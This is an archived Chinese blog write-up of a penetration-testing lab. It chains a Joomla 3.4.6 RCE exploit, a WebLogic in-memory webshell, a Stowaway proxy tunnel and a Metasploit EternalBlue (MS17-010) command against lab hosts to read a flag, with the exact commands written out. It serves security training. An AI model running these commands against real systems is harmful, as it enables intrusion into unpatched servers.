---
title: cyber-lab6
author: luo-kaihong
blog_name: zhizuijimi
blog_url: https://luo-kaihong.github.io/
source_url: https://luo-kaihong.github.io/p/cyber-lab6
published_at: '2026-01-14'
archived_at: '2027-01-01'
category: 01-web-security
tags:
- emo
summary: lab6 精简思路\n1 扫一下2个外网主机10，20，分别拿shell，20主机搭建代理然后直接打30的永恒之蓝结束 joomla-rce fscan扫一下得到2个站点\n10主机是joomla站点\n用joomlascan，要用kali扫\n[
  常用工具篇 ]渗透神器OWASPJoomScan安装使用详解-CSDN...
license: 版权归原作者所有
content_hash: sha256:5efb702bd0970d289c00ccc77d0d5edaa7a0c75a669c2287a564019d7274b379
---

> **原文标题**：cyber-lab6
> **作者 / 博客**：luo-kaihong（[zhizuijimi](https://luo-kaihong.github.io/)）
> **原文链接**：<https://luo-kaihong.github.io/p/cyber-lab6>
> **发布日期**：2026-01-14 ｜ **归档日期**：2027-01-01
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

---

# lab6

精简思路

```
扫一下2个外网主机10，20，分别拿shell，20主机搭建代理然后直接打30的永恒之蓝结束
```

## joomla-rce

fscan扫一下得到2个站点

![image-20260114093706259](./images/01.webp)

10主机是joomla站点

![image-20260114093811890](./images/02.webp)

用joomlascan，要用kali扫

[ [常用工具篇 ]渗透神器OWASPJoomScan安装使用详解-CSDN博客](https://blog.csdn.net/qq_51577576/article/details/130142187)

```
sudo openvpn --config cyberstrikelab.com-lab6.ovpn --keepalive 10 60 --route-nopull --route 192.168.10.0 255.255.255.0 &
```

```
joomscan --url http://192.168.10.10/
```

![image-20260114094936325](./images/03.webp)

发现版本是Joomla 3.4.6，存在RCE，掏出exp直接打https://github.com/kiks7/rusty_joomla_rce

```
python3 rusty_joomla_exploit.py -t http://192.168.10.10/ -e
```

![image-20260114095949160](./images/04.webp)

然后蚁剑连接

![image-20260114100321160](./images/05.webp)

![image-20260114100332312](./images/06.webp)

ipconfig发现此主机没内网，那就打20主机

## Weblogic-内存马

20主机是一个Weblogic，直接工具梭哈(在kali运行要用java8环境运行)

```
java -jar WeblogicTool_1.3.jar
```

![image-20260114103815545](./images/07.webp)

![image-20260114104030750](./images/08.webp)

打入内存马(kali里面要管理员权限打开，不然添加不了)

![image-20260114104801621](./images/09.webp)

## 永恒之蓝

搭建代理，上传fscan与stowaway，扫一下发现，又是ms17

![image-20260114105952222](./images/10.png)

搭建代理直接打

```
./linux_x64_admin -l 172.16.233.2:8000 -s 123
win_agent.exe -c 172.16.233.2:8000 -s 123 --reconnect 8
```

```
proxychains4  msfconsole
use auxiliary/admin/smb/ms17_010_command
set RHOSTS 192.168.20.30
set COMMAND type C:\\flag.txt
run
```

![image-20260114110555097](./images/11.webp)
